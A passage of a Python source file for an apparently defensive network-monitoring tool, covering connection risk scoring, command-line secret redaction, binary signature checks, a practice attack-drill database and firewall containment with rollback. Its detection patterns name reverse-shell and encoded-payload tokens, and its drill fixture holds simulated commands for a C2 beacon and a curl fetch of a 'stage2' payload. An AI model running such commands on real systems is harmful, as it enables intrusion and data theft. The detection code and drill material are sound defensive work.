    if "(deleted)" in exe_lower:
        score += 35
        reasons.append("+35 Process running from unlinked/deleted executable on disk")
        mitre.append("T1070.004")

    is_listener = sock.status.upper() == "LISTEN"
    if is_listener and sock.local_ip in ("0.0.0.0", "::", "*"):
        if sock.local_port in EXPOSED_SENSITIVE_PORTS:
            score += 35
            reasons.append(f"+35 Exposed wildcard listener on {EXPOSED_SENSITIVE_PORTS[sock.local_port]} port {sock.local_port} (0.0.0.0/::)")
            mitre.append("T1021/T1190")
        else:
            score += 12
            reasons.append(f"+12 Wildcard interface listener on port {sock.local_port}")
    elif is_listener and local_cls == "LOOPBACK":
        advisory.append("Bound strictly to loopback (127.0.0.1/::1); not reachable externally.")

    if not is_listener and sock.remote_port in C2_COMMON_PORTS:
        score += 30
        reasons.append(f"+30 Outbound connection to common C2/reverse-shell port {sock.remote_port}")
        mitre.append("T1571")

    if remote_cls == "PUBLIC" and pname in SHELL_OR_LOLBIN_NAMES:
        score += 25
        reasons.append(f"+25 Shell/LOLBin ({proc.name}) talking directly to PUBLIC IP {sock.remote_ip}")
        mitre.append("T1059/T1071")
    elif remote_cls == "PUBLIC":
        score += 8
        reasons.append(f"+8 External PUBLIC IP connection ({sock.remote_ip}:{sock.remote_port})")

    parent_names = {p.name.lower() for p in ancestry[:-1]}
    if (parent_names & SUSPICIOUS_PARENT_TRIGGERS) and (pname in SHELL_OR_LOLBIN_NAMES or "python" in pname or "node" in pname):
        score += 28
        reasons.append("+28 Document/viewer parent spawned scripting or network-capable child")
        mitre.append("T1566/T1059")

    if any(tok in cmd_lower for tok in ("-enc ", "encodedcommand", "base64 -d", "bash -i", "/dev/tcp/")):
        score += 25
        reasons.append("+25 Suspicious inline shell/encoded payload pattern in command line")
        mitre.append("T1027")

    if proc.pid > 4 and not proc.exe and remote_cls == "PUBLIC":
        score += 10
        reasons.append("+10 Executable path unavailable (insufficient privilege or transient binary)")

    if intel is not None:
        ioc_hit = intel.match_remote_ip(sock.remote_ip)
        if ioc_hit:
            score += 35
            reasons.append(f"+35 Offline indicator match: {ioc_hit}")
            mitre.append("T1071")
        if pname in intel.allowlist_procs or intel.is_allowlisted_ip(sock.remote_ip):
            score = max(0, score - 15)
            reasons.append("-15 Matched local offline allowlist policy")
        for rule in intel.custom_rules:
            r_proc = str(rule.get("process_contains", "")).lower()
            r_port = rule.get("remote_port")
            if (r_proc and r_proc in pname) or (r_port is not None and int(r_port) == sock.remote_port):
                pts = int(rule.get("score", 15))
                score += pts
                reasons.append(f"+{pts} {rule.get('description', 'Custom offline rule matched')}")

    if score == 0:
        if remote_cls in ("LOOPBACK", "NONE") and local_cls in ("LOOPBACK", "RFC1918", "LINK-LOCAL"):
            reasons.append("+0 Local loopback/LAN traffic with no suspicious indicators")
        else:
            score = 5
            reasons.append("+5 Normal baseline endpoint network activity")

    score = max(0, min(100, score))
    level = "CRIT" if score >= 75 else ("HIGH" if score >= 50 else ("MED" if score >= 25 else "LOW"))
    seen_mitre = []
    for t in mitre:
        if t not in seen_mitre:
            seen_mitre.append(t)
    return RiskAssessment(score=score, level=level, reasons=reasons, mitre_tags=seen_mitre, local_cidr_class=local_cls, remote_cidr_class=remote_cls, advisory_notes=advisory)


# ============================================================================
# 7. BOUNDED LAZY ENRICHMENT & SECRET REDACTION
# ============================================================================

_REDACT_PATTERNS = [
    (re.compile(r"(?i)(authorization:\s*bearer\s+)([^\s\"']+)"), r"\1***REDACTED***"),
    (re.compile(r"(?i)(authorization:\s*basic\s+)([^\s\"']+)"), r"\1***REDACTED***"),
    (re.compile(r"(?i)((?:--?(?:api[-_]?key|token|secret|password|passwd|pwd|auth|bearer|access[-_]?token|private[-_]?key))[=\s]+)([^\s\"']+)"), r"\1***REDACTED***"),
    (re.compile(r"(?i)\b((?:API_KEY|SECRET_KEY|ACCESS_TOKEN|AUTH_TOKEN|AWS_SECRET_ACCESS_KEY|GITHUB_TOKEN|PASSWORD|DB_PASS)\s*=\s*)([^\s\"']+)"), r"\1***REDACTED***"),
    (re.compile(r"\b(gh[pousr]_[A-Za-z0-9_]{12,})\b"), "***REDACTED_GH_TOKEN***"),
    (re.compile(r"\b(AKIA[0-9A-Z]{16})\b"), "***REDACTED_AWS_KEY***"),
    (re.compile(r"\b(eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})\b"), "***REDACTED_JWT***"),
    (re.compile(r"(https?://[^:\s/@]+:)([^@\s]+)(@)"), r"\1***REDACTED***\3"),
]


def redact_cmdline(cmdline: str) -> str:
    if not cmdline:
        return "<unavailable>"
    out = cmdline
    for pattern, repl in _REDACT_PATTERNS:
        out = pattern.sub(repl, out)
    return out


def _compute_sha256(path: str) -> str:
    if not path or not os.path.isfile(path):
        return "N/A (binary path unavailable or virtual)"
    try:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            while True:
                chunk = f.read(65536)
                if not chunk:
                    break
                h.update(chunk)
        return h.hexdigest()
    except PermissionError:
        return "PERMISSION_DENIED (elevate for hash)"
    except OSError as exc:
        return f"UNREADABLE ({exc.errno})"


def _check_os_signature(path: str) -> Tuple[str, str]:
    if not path or not os.path.isfile(path):
        return "UNAVAILABLE", "No readable on-disk binary path to inspect."
    sys_name = platform.system()
    if sys_name == "Darwin":
        try:
            proc = subprocess.run(["codesign", "-dv", "--verbose=2", path], capture_output=True, text=True, timeout=1.5, check=False)
            combined = (proc.stderr or "") + "\n" + (proc.stdout or "")
            if proc.returncode == 0:
                auths = [l.split("=", 1)[1].strip() for l in combined.splitlines() if l.startswith("Authority=")]
                team = next((l.split("=", 1)[1].strip() for l in combined.splitlines() if l.startswith("TeamIdentifier=")), "")
                if auths:
                    return "SIGNED", f"codesign: {auths[0]} (Team: {team or 'Apple/Platform'})"
                if "Signature=adhoc" in combined:
                    return "AD-HOC", "codesign: ad-hoc signed (no Developer ID authority)"
                return "SIGNED", "codesign: valid signature"
            if "not signed at all" in combined.lower():
                return "UNSIGNED", "codesign: binary is NOT signed"
            return "UNVERIFIED", combined.strip().splitlines()[0] if combined.strip() else "codesign check failed"
        except Exception as exc:
            return "ERROR", f"codesign error: {exc}"
    if sys_name == "Windows":
        try:
            escaped = path.replace("'", "''")
            cmd = f"$s = Get-AuthenticodeSignature -LiteralPath '{escaped}'; Write-Output \"$($s.Status)|$($s.SignerCertificate.Subject)\""
            proc = subprocess.run(["powershell", "-NoProfile", "-Command", cmd], capture_output=True, text=True, timeout=2.5, check=False)
            line = proc.stdout.strip().splitlines()[-1] if proc.stdout.strip() else ""
            if "|" in line:
                st, subj = line.split("|", 1)
                return st.upper(), f"Authenticode: {st} ({subj or 'no subject'})"
            return "UNVERIFIED", "Authenticode status unavailable"
        except Exception as exc:
            return "ERROR", f"Authenticode error: {exc}"
    try:
        st = os.stat(path)
        owner = "root" if st.st_uid == 0 else f"uid={st.st_uid}"
        perm_note = "world-writable!" if (st.st_mode & 0o002) else f"mode={oct(st.st_mode & 0o777)}"
        return "LINUX-NO-KERNEL-SIG", f"Linux has no universal kernel binary signature; ELF owner={owner}, {perm_note}"
    except OSError:
        return "LINUX-NO-KERNEL-SIG", "Linux has no universal kernel binary signature."


class LazyEnrichmentCache:
    """Bounded LRU cache (256 entries) for on-demand SHA-256 & signature checks."""

    def __init__(self, max_entries: int = 256) -> None:
        self.max_entries = max(16, int(max_entries))
        self._cache: "OrderedDict[str, Tuple[str, str, str]]" = OrderedDict()
        self._lock = threading.Lock()

    def clear(self) -> None:
        with self._lock:
            self._cache.clear()

    def __len__(self) -> int:
        with self._lock:
            return len(self._cache)

    def enrich(self, exe_path: str, cmdline: str, force_refresh: bool = False) -> EnrichmentInfo:
        redacted = redact_cmdline(cmdline)
        key = exe_path or ""
        if not force_refresh and key:
            with self._lock:
                if key in self._cache:
                    self._cache.move_to_end(key)
                    sha256, sig_status, sig_detail = self._cache[key]
                    return EnrichmentInfo(exe_path, sha256, sig_status, sig_detail, redacted, cached=True)

        sha256 = _compute_sha256(key)
        sig_status, sig_detail = _check_os_signature(key)
        if key:
            with self._lock:
                self._cache[key] = (sha256, sig_status, sig_detail)
                self._cache.move_to_end(key)
                while len(self._cache) > self.max_entries:
                    self._cache.popitem(last=False)
        return EnrichmentInfo(exe_path or "<unknown>", sha256, sig_status, sig_detail, redacted, cached=False)


# ============================================================================
# 8. ISOLATED PRACTICE SQLITE FIXTURE (practice_soc.db)
# ============================================================================

_SEED_PROCESSES = [
    (1, 0, "systemd", "/sbin/systemd", "/sbin/systemd --system", "root"),
    (412, 1, "sshd", "/usr/sbin/sshd", "/usr/sbin/sshd -D", "root"),
    (820, 1, "launchd-agent", "/usr/libexec/agent", "/usr/libexec/agent --user", "analyst"),
    (1204, 820, "python3", "/usr/bin/python3", "/usr/bin/python3 -m debugpy --listen 0.0.0.0:5678 --wait-for-client", "analyst"),
    (1550, 820, "bash", "/bin/bash", "/bin/bash -c /tmp/.cache_upd --token=hj_demo_secret_token_9911", "analyst"),
    (1559, 1550, "updater.bin", "/tmp/.cache_upd/updater.bin", "/tmp/.cache_upd/updater.bin --beacon 185.220.101.42:4444 --api-key=SK_TEST_998877", "analyst"),
    (1890, 820, "node", "/usr/local/bin/node", "node server.js --port 3000 --env=dev", "analyst"),
    (2104, 820, "Google Chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "Google Chrome --type=network", "analyst"),
    (2410, 1, "Preview", "/System/Applications/Preview.app/Contents/MacOS/Preview", "Preview invoice_2026.pdf", "analyst"),
    (2415, 2410, "curl", "/usr/bin/curl", "curl -sS -H Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.sig https://198.51.100.77:8443/stage2", "analyst"),
    (2700, 1, "docker-proxy", "/usr/bin/docker-proxy", "/usr/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 2375", "root"),
]

_SEED_SOCKETS = [
    (1559, "TCP", "IPv4", "192.168.1.44", 51422, "185.220.101.42", 4444, "ESTABLISHED", "DRILL-BEACON", "Temp-path binary beaconing to external IOC IP on port 4444", 0),
    (2415, "TCP", "IPv4", "192.168.1.44", 51488, "198.51.100.77", 8443, "SYN_SENT", "DRILL-LINEAGE", "Document viewer spawned curl to external stage2 host (JWT in cmdline)", 1),
    (1204, "TCP", "IPv4", "0.0.0.0", 5678, "*", 0, "LISTEN", "DRILL-EXPOSED", "Exposed Python debugpy listener bound to all interfaces (0.0.0.0:5678)", 0),
    (412, "TCP", "IPv4", "0.0.0.0", 22, "*", 0, "LISTEN", "DRILL-SSH", "SSH daemon listening on 0.0.0.0:22", 0),
    (2700, "TCP", "IPv4", "0.0.0.0", 2375, "*", 0, "LISTEN", "DRILL-DOCKER", "Unencrypted Docker API exposed on 0.0.0.0:2375", 2),
    (1890, "TCP", "IPv4", "127.0.0.1", 3000, "*", 0, "LISTEN", "DRILL-LOCALDEV", "Local Node.js dev server safely bound to loopback", 0),
    (1890, "TCP", "IPv4", "127.0.0.1", 52100, "127.0.0.1", 5432, "ESTABLISHED", "DRILL-LOCALDEV", "Local dev backend connected to local PostgreSQL", 0),
    (2104, "TCP", "IPv4", "192.168.1.44", 51902, "142.250.190.46", 443, "ESTABLISHED", "DRILL-HTTPS", "Normal signed browser HTTPS traffic", 0),
    (820, "UDP", "IPv4", "192.168.1.44", 5353, "224.0.0.251", 5353, "STATELESS", "DRILL-MDNS", "Local mDNS multicast service discovery", 0),
]

_SEED_IOCS = [
    ("185.220.101.42", "ip", "Simulated C2 Beacon Exit Node (Practice Drill)"),
    ("198.51.100.0/24", "cidr", "TEST-NET-2 Simulated Staging Range (Practice Drill)"),
]

_SEED_ALLOWLIST = [
    ("Google Chrome", "process", "Signed corporate browser"),
    ("142.250.0.0/15", "cidr", "Google HTTPS edge range"),
]


def ensure_practice_db(db_path: str) -> str:
    abs_path = os.path.abspath(db_path)
    first_init = not os.path.exists(abs_path)
    conn = sqlite3.connect(abs_path)
    try:
        cur = conn.cursor()
        cur.execute("CREATE TABLE IF NOT EXISTS drill_meta (key TEXT PRIMARY KEY, value TEXT NOT NULL)")
        cur.execute("CREATE TABLE IF NOT EXISTS processes (pid INTEGER PRIMARY KEY, ppid INTEGER NOT NULL, name TEXT NOT NULL, exe TEXT NOT NULL, cmdline TEXT NOT NULL, username TEXT NOT NULL)")
        cur.execute("CREATE TABLE IF NOT EXISTS sockets (id INTEGER PRIMARY KEY AUTOINCREMENT, pid INTEGER NOT NULL, proto TEXT NOT NULL, family TEXT NOT NULL, local_ip TEXT NOT NULL, local_port INTEGER NOT NULL, remote_ip TEXT NOT NULL, remote_port INTEGER NOT NULL, status TEXT NOT NULL, scenario_tag TEXT NOT NULL, scenario_note TEXT NOT NULL, phase INTEGER NOT NULL DEFAULT 0)")
        cur.execute("CREATE TABLE IF NOT EXISTS indicators (indicator TEXT PRIMARY KEY, kind TEXT NOT NULL, label TEXT NOT NULL)")
        cur.execute("CREATE TABLE IF NOT EXISTS allowlist (entry TEXT PRIMARY KEY, kind TEXT NOT NULL, note TEXT NOT NULL)")
        if first_init or cur.execute("SELECT COUNT(*) FROM processes").fetchone()[0] == 0:
            cur.execute("INSERT OR REPLACE INTO drill_meta(key, value) VALUES ('schema_version', '1')")
            cur.executemany("INSERT OR REPLACE INTO processes(pid, ppid, name, exe, cmdline, username) VALUES (?, ?, ?, ?, ?, ?)", _SEED_PROCESSES)
            cur.executemany("INSERT INTO sockets(pid, proto, family, local_ip, local_port, remote_ip, remote_port, status, scenario_tag, scenario_note, phase) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)", _SEED_SOCKETS)
            cur.executemany("INSERT OR REPLACE INTO indicators(indicator, kind, label) VALUES (?, ?, ?)", _SEED_IOCS)
            cur.executemany("INSERT OR REPLACE INTO allowlist(entry, kind, note) VALUES (?, ?, ?)", _SEED_ALLOWLIST)
            conn.commit()
    finally:
        conn.close()
    return abs_path


def load_practice_snapshot(db_path: str, tick: int = 0) -> Tuple[CollectorSnapshot, OfflineIntelContext]:
    abs_path = ensure_practice_db(db_path)
    conn = sqlite3.connect(f"file:{abs_path}?mode=ro", uri=True)
    try:
        cur = conn.cursor()
        procs: Dict[int, ProcessInfo] = {
            int(pid): ProcessInfo(pid=int(pid), ppid=int(ppid), name=str(name), exe=str(exe), cmdline=str(cmdline), username=str(user))
            for pid, ppid, name, exe, cmdline, user in cur.execute("SELECT pid, ppid, name, exe, cmdline, username FROM processes")
        }
        sockets: List[SocketRecord] = []
        for pid, proto, family, lip, lport, rip, rport, status, stag, snote, phase in cur.execute("SELECT pid, proto, family, local_ip, local_port, remote_ip, remote_port, status, scenario_tag, scenario_note, phase FROM sockets"):
            ph = int(phase)
            if ph == 1 and (tick % 2 == 1):
                continue
            if ph == 2 and (tick % 3 == 2):
                continue
            sockets.append(SocketRecord(pid=int(pid), proto=str(proto), family=str(family), local_ip=str(lip), local_port=int(lport), remote_ip=str(rip), remote_port=int(rport), status=str(status), scenario_tag=str(stag), scenario_note=str(snote)))

        intel = OfflineIntelContext(source_label=os.path.basename(abs_path))
        for ind, kind, label in cur.execute("SELECT indicator, kind, label FROM indicators"):
            if kind == "ip":
                intel.ioc_ips[str(ind)] = str(label)
            elif kind == "cidr":
                try:
                    intel.ioc_cidrs.append((ipaddress.ip_network(str(ind), strict=False), str(label)))
                except ValueError:
                    pass
        for entry, kind, _note in cur.execute("SELECT entry, kind, note FROM allowlist"):
            if kind == "process":
                intel.allowlist_procs.add(str(entry).lower())
            elif kind == "cidr":
                try:
                    intel.allowlist_cidrs.append(ipaddress.ip_network(str(entry), strict=False))
                except ValueError:
                    pass
    finally:
        conn.close()

    return CollectorSnapshot(processes=procs, sockets=sockets, coverage="FULL", coverage_reason="Isolated Practice DB fixture (all drill scenarios visible).", backend=f"sqlite-practice ({os.path.basename(abs_path)})", timestamp=time.time()), intel


# ============================================================================
# 9. SAFE OUTBOUND FIREWALL CONTAINMENT & ROLLBACK
# ============================================================================


def _validate_target(ip_str: str, port: int, proto: str) -> Tuple[str, int, str]:
    cleaned_ip = (ip_str or "").split("%", 1)[0].strip()
    if not cleaned_ip or cleaned_ip == "*":
        raise ValueError("Cannot block wildcard/unspecified remote endpoint '*'.")
    addr = ipaddress.ip_address(cleaned_ip)
    if addr.is_loopback or addr.is_unspecified:
        raise ValueError(f"Refusing to block loopback/unspecified address ({addr}).")
    if not (0 <= int(port) <= 65535):
        raise ValueError(f"Invalid port: {port}")
    p = (proto or "TCP").upper()
    return str(addr), int(port), p if p in ("TCP", "UDP") else "TCP"


class FirewallAdapter:
    ANCHOR_NAME = "hj_soc_pulse"

    def __init__(self, enforce: bool = False, keep_blocks: bool = False) -> None:
        self.enforce = enforce
        self.keep_blocks = keep_blocks
        self.os_name = platform.system()
        self.backend = self._detect_backend()
        self._rules: Dict[str, FirewallRule] = {}
        self._order: List[str] = []

    def _detect_backend(self) -> str:
        if self.os_name == "Darwin":
            return "pfctl-anchor"
        if self.os_name == "Windows":
            return "netsh-advfirewall"
        if self.os_name == "Linux":
            if shutil.which("nft"):
                return "nftables"
            if shutil.which("iptables"):
                return "iptables"
            return "iptables (not found)"
        return f"unsupported ({self.os_name})"

    @staticmethod
    def _target_key(ip: str, port: int, proto: str) -> str:
        return f"{ip}:{port}/{proto.upper()}"

    def is_blocked(self, ip: str, port: int, proto: str) -> bool:
        return self._target_key(ip, port, proto) in self._rules

    @property
    def active_count(self) -> int:
        return len(self._rules)

    def list_rules(self) -> List[FirewallRule]:
        return [self._rules[k] for k in self._order if k in self._rules]

    def build_preview(self, ip_str: str, port: int, proto: str) -> FirewallRule:
        ip, port, proto = _validate_target(ip_str, port, proto)
        safe_id = f"{ip.replace(':', '_').replace('.', '_')}_{port}_{proto}"
        rule_id = f"HJ_PULSE_{safe_id}"
        p_low = proto.lower()

        if self.os_name == "Darwin":
            rule_line = f"block drop out quick proto {p_low} from any to {ip} port {port}"
            preview = f'printf "{rule_line}\\n" | sudo pfctl -a {self.ANCHOR_NAME} -f -'
            rollback = f"sudo pfctl -a {self.ANCHOR_NAME} -F rules"
        elif self.os_name == "Windows":
            port_arg = f"remoteport={port}" if port > 0 else ""
            preview = f'netsh advfirewall firewall add rule name="{rule_id}" dir=out action=block remoteip={ip} protocol={proto} {port_arg}'.strip()
            rollback = f'netsh advfirewall firewall delete rule name="{rule_id}"'
        else:
            ip_kw = "ip6" if ":" in ip else "ip"
            if self.backend == "nftables":
                dport = f"{p_low} dport {port}" if port > 0 else f"meta l4proto {p_low}"
                preview = f"sudo nft add rule inet {self.ANCHOR_NAME} output {ip_kw} daddr {ip} {dport} drop"
                rollback = f"sudo nft delete table inet {self.ANCHOR_NAME}"
            else:
                bin_name = "ip6tables" if ":" in ip else "iptables"
                dport = f"--dport {port}" if port > 0 else ""
                preview = f'sudo {bin_name} -I OUTPUT -d {ip} -p {p_low} {dport} -m comment --comment "{rule_id}" -j DROP'.replace("  ", " ")
                rollback = f'sudo {bin_name} -D OUTPUT -d {ip} -p {p_low} {dport} -m comment --comment "{rule_id}" -j DROP'.replace("  ", " ")

        return FirewallRule(rule_id=rule_id, target_ip=ip, target_port=port, proto=proto, os_name=self.os_name, backend=self.backend, preview_cmd=preview, rollback_cmd=rollback, applied=False, dry_run=not self.enforce)

    def apply_block(self, ip_str: str, port: int, proto: str, practice_mode: bool = False) -> Tuple[bool, str]:
        rule = self.build_preview(ip_str, port, proto)
        key = self._target_key(rule.target_ip, rule.target_port, rule.proto)
        if key in self._rules:
            return True, f"Already blocked in session: {key}"
        if not self.enforce or practice_mode:
            rule.dry_run = True
            rule.applied = False
            self._rules[key] = rule
            self._order.append(key)
            return True, f"[DRY-RUN] Marked {key} as BLK. Preview: {rule.preview_cmd}"
        ok, msg = self._exec_apply(rule)
        if ok:
            rule.dry_run = False
            rule.applied = True
            self._rules[key] = rule
            self._order.append(key)
        return ok, msg

    def undo_target(self, ip_str: str, port: int, proto: str) -> Tuple[bool, str]:
        try:
            ip, port, proto = _validate_target(ip_str, port, proto)
            key = self._target_key(ip, port, proto)
        except ValueError:
            key = ""
        return self._undo_key(key) if (key and key in self._rules) else self.undo_last()

    def undo_last(self) -> Tuple[bool, str]:
        if not self._order:
            return False, "No active session firewall blocks to undo."
        return self._undo_key(self._order[-1])

    def _undo_key(self, key: str) -> Tuple[bool, str]:
        rule = self._rules.get(key)
        if not rule:
            return False, f"Rule {key} not active."
        if rule.dry_run or not rule.applied:
            self._rules.pop(key, None)
            if key in self._order:
                self._order.remove(key)
            return True, f"[DRY-RUN] Rolled back simulated block for {key}"
        ok, msg = self._exec_rollback(rule)
        if ok:
            self._rules.pop(key, None)
            if key in self._order:
                self._order.remove(key)
        return ok, msg

    def rollback_all(self, force: bool = False) -> List[str]:
        if self.keep_blocks and not force:
            return []
        logs = []
        for key in list(reversed(self._order)):
            _ok, msg = self._undo_key(key)
            logs.append(msg)
        return logs

    def _exec_apply(self, rule: FirewallRule) -> Tuple[bool, str]:
        ip, port, p_low = rule.target_ip, rule.target_port, rule.proto.lower()
        try:
            if self.os_name == "Darwin":
                lines = [f"block drop out quick proto {r.proto.lower()} from any to {r.target_ip} port {r.target_port}" for r in self.list_rules() if r.applied and not r.dry_run]
                lines.append(f"block drop out quick proto {p_low} from any to {ip} port {port}")
                proc = subprocess.run(["pfctl", "-a", self.ANCHOR_NAME, "-f", "-"], input="\n".join(lines) + "\n", capture_output=True, text=True, timeout=3.0, check=False)
                return (True, f"Enforced pfctl anchor rule for {ip}:{port}/{rule.proto}") if proc.returncode == 0 else (False, f"pfctl failed: {proc.stderr.strip()}")
            if self.os_name == "Windows":
                args = ["netsh", "advfirewall", "firewall", "add", "rule", f"name={rule.rule_id}", "dir=out", "action=block", f"remoteip={ip}", f"protocol={rule.proto}"]
                if port > 0:
                    args.append(f"remoteport={port}")
                proc = subprocess.run(args, capture_output=True, text=True, timeout=4.0, check=False)
                return (True, f"Enforced Windows Firewall block {rule.rule_id}") if proc.returncode == 0 else (False, f"netsh failed: {proc.stderr.strip() or proc.stdout.strip()}")
            if self.os_name == "Linux":
                if self.backend == "nftables":
                    subprocess.run(["nft", "add", "table", "inet", self.ANCHOR_NAME], capture_output=True, check=False)
                    subprocess.run(["nft", "add", "chain", "inet", self.ANCHOR_NAME, "output", "{ type filter hook output priority 0 ; policy accept ; }"], capture_output=True, check=False)
                    args = ["nft", "add", "rule", "inet", self.ANCHOR_NAME, "output", "ip6" if ":" in ip else "ip", "daddr", ip]
                    if port > 0:
                        args.extend([p_low, "dport", str(port)])
                    args.append("drop")
                    proc = subprocess.run(args, capture_output=True, text=True, timeout=3.0, check=False)
                    return (True, f"Enforced nftables rule for {ip}:{port}/{rule.proto}") if proc.returncode == 0 else (False, f"nft failed: {proc.stderr.strip()}")
                bin_name = "ip6tables" if ":" in ip else "iptables"
                args = [bin_name, "-I", "OUTPUT", "-d", ip, "-p", p_low]
                if port > 0:
                    args.extend(["--dport", str(port)])
                args.extend(["-m", "comment", "--comment", rule.rule_id, "-j", "DROP"])
                proc = subprocess.run(args, capture_output=True, text=True, timeout=3.0, check=False)
                return (True, f"Enforced {bin_name} DROP rule for {ip}:{port}/{rule.proto}") if proc.returncode == 0 else (False, f"{bin_name} failed: {proc.stderr.strip()}")
            return False, f"Unsupported OS: {self.os_name}"
        except Exception as exc:
            return False, f"Firewall error: {exc}"

    def _exec_rollback(self, rule: FirewallRule) -> Tuple[bool, str]:
        ip, port, p_low = rule.target_ip, rule.target_port, rule.proto.lower()
        try:
            if self.os_name == "Darwin":
                rem = [r for r in self.list_rules() if r.applied and not r.dry_run and r.rule_id != rule.rule_id]
                if not rem:
                    proc = subprocess.run(["pfctl", "-a", self.ANCHOR_NAME, "-F", "rules"], capture_output=True, text=True, timeout=3.0, check=False)
                else:
                    payload = "\n".join(f"block drop out quick proto {r.proto.lower()} from any to {r.target_ip} port {r.target_port}" for r in rem) + "\n"
                    proc = subprocess.run(["pfctl", "-a", self.ANCHOR_NAME, "-f", "-"], input=payload, capture_output=True, text=True, timeout=3.0, check=False)
                return (True, f"Rolled back pfctl rule for {ip}:{port}/{rule.proto}") if proc.returncode == 0 else (False, f"pfctl rollback failed: {proc.stderr.strip()}")
            if self.os_name == "Windows":
                proc = subprocess.run(["netsh", "advfirewall", "firewall", "delete", "rule", f"name={rule.rule_id}"], capture_output=True, text=True, timeout=4.0, check=False)
                return (True, f"Rolled back Windows Firewall rule {rule.rule_id}") if proc.returncode == 0 else (False, f"netsh rollback failed: {proc.stderr.strip() or proc.stdout.strip()}")
            if self.os_name == "Linux":
                if self.backend == "nftables":
                    rem = [r for r in self.list_rules() if r.applied and not r.dry_run and r.rule_id != rule.rule_id]
                    if not rem:
                        proc = subprocess.run(["nft", "delete", "table", "inet", self.ANCHOR_NAME], capture_output=True, text=True, timeout=3.0, check=False)
                        return (True, f"Rolled back nftables table {self.ANCHOR_NAME}") if proc.returncode == 0 else (False, f"nft rollback failed: {proc.stderr.strip()}")
                    subprocess.run(["nft", "flush", "chain", "inet", self.ANCHOR_NAME, "output"], capture_output=True, check=False)
                    for r in rem:
                        args = ["nft", "add", "rule", "inet", self.ANCHOR_NAME, "output", "ip6" if ":" in r.target_ip else "ip", "daddr", r.target_ip]
                        if r.target_port > 0:
                            args.extend([r.proto.lower(), "dport", str(r.target_port)])
                        args.append("drop")
                        subprocess.run(args, capture_output=True, check=False)
                    return True, f"Rolled back nftables rule for {ip}:{port}/{rule.proto}"
                bin_name = "ip6tables" if ":" in ip else "iptables"
                args = [bin_name, "-D", "OUTPUT", "-d", ip, "-p", p_low]
                if port > 0:
                    args.extend(["--dport", str(port)])
                args.extend(["-m", "comment", "--comment", rule.rule_id, "-j", "DROP"])
                proc = subprocess.run(args, capture_output=True, text=True, timeout=3.0, check=False)
                return (True, f"Rolled back {bin_name} rule for {ip}:{port}/{rule.proto}") if proc.returncode == 0 else (False, f"{bin_name} rollback failed: {proc.stderr.strip()}")
            return False, "Unsupported OS"
        except Exception as exc:
            return False, f"Rollback error: {exc}"


# ============================================================================
# 10. ENGINE CONTROLLER
# ============================================================================


class PulseEngine:
    def __init__(self, mode: str = "live", practice_db_path: str = DEFAULT_PRACTICE_DB, rules_path: Optional[str] = None, enforce_firewall: bool = False, keep_blocks: bool = False, theme_mode: str = "system") -> None:
        self.mode = "practice" if mode == "practice" else "live"
        self.practice_db_path = practice_db_path
        self.rules_path = rules_path
        self.external_intel = OfflineIntelContext.from_json_file(rules_path) if rules_path else OfflineIntelContext()
        self.workspace = EphemeralWorkspace(keep_blocks=keep_blocks)
        self.theme = ThemeManager(mode=theme_mode)
        self.firewall = FirewallAdapter(enforce=enforce_firewall, keep_blocks=keep_blocks)
        self.diff_engine = DiffEngine()
        self.enrichment_cache = LazyEnrichmentCache(max_entries=256)
        self.workspace.register_cleanup(self.enrichment_cache.clear)
        self.workspace.register_cleanup(self.firewall.rollback_all)

        self.tick = 0
        self.paused = False
        self.sort_by = "risk"
        self.view_preset = "all"
        self.filter_text = ""
        self.status_banner = "Ready. Click any row or press Enter for chain detail, h for Help."
        self.last_snapshot: Optional[CollectorSnapshot] = None
        self.last_diff = DiffResult(set(), set(), 0, 0, 0)
        self.all_rows: List[ConnectionRow] = []
        self.filtered_rows: List[ConnectionRow] = []
        self.pid_socket_counts: Dict[int, int] = {}

    def toggle_mode(self) -> str:
        self.mode = "practice" if self.mode == "live" else "live"
        self.diff_engine.reset()
        self.enrichment_cache.clear()
        self.status_banner = "Switched to PRACTICE mode (isolated practice_soc.db; host firewall untouched)." if self.mode == "practice" else "Switched to LIVE mode (read-only OS scan; practice_soc.db untouched)."
        self.refresh()
        return self.mode

    def cycle_sort(self) -> str:
        order = ["risk", "pid", "name", "status", "remote"]
        idx = (order.index(self.sort_by) + 1) % len(order) if self.sort_by in order else 0
        self.sort_by = order[idx]
        self.apply_filter_and_sort()
        self.status_banner = f"Sort: {self.sort_by.upper()}"
        return self.sort_by

    def cycle_view_preset(self) -> str:
        idx = (VIEW_PRESETS.index(self.view_preset) + 1) % len(VIEW_PRESETS)
        self.view_preset = VIEW_PRESETS[idx]
        self.apply_filter_and_sort()
        self.status_banner = f"View Filter: {self.view_preset.upper()} ({len(self.filtered_rows)} shown)"
        return self.view_preset

    def summary_counts(self) -> Dict[str, int]:
        return {
            "crit": sum(1 for r in self.all_rows if r.risk.level == "CRIT"),
            "high": sum(1 for r in self.all_rows if r.risk.level == "HIGH"),
            "listeners": sum(1 for r in self.all_rows if r.socket.status == "LISTEN"),
            "external": sum(1 for r in self.all_rows if r.risk.remote_cidr_class == "PUBLIC"),
        }

    def refresh(self) -> None:
        self.theme.refresh_system_theme()
        self.tick += 1
        if self.mode == "practice":
            snap, intel = load_practice_snapshot(self.practice_db_path, tick=self.tick)
            if self.rules_path:
                intel.custom_rules.extend(self.external_intel.custom_rules)
                intel.ioc_ips.update(self.external_intel.ioc_ips)
                intel.ioc_cidrs.extend(self.external_intel.ioc_cidrs)
                intel.allowlist_procs.update(self.external_intel.allowlist_procs)
                intel.allowlist_cidrs.extend(self.external_intel.allowlist_cidrs)
        else:
            snap = collect_live_snapshot()
            intel = self.external_intel

        self.last_snapshot = snap
        diff = self.diff_engine.compute(s.key for s in snap.sockets)
        self.last_diff = diff

        pid_counts: Dict[int, int] = {}
        rows: List[ConnectionRow] = []
        for sock in snap.sockets:
            pid_counts[sock.pid] = pid_counts.get(sock.pid, 0) + 1
            ancestry, truncated, cycle = build_process_chain(sock.pid, snap.processes)
            proc = ancestry[-1]
            risk = score_connection(sock, proc, ancestry, intel=intel)
            is_new = sock.key in diff.new_keys
            is_blk = self.firewall.is_blocked(sock.remote_ip, sock.remote_port, sock.proto)
            tags: List[str] = []
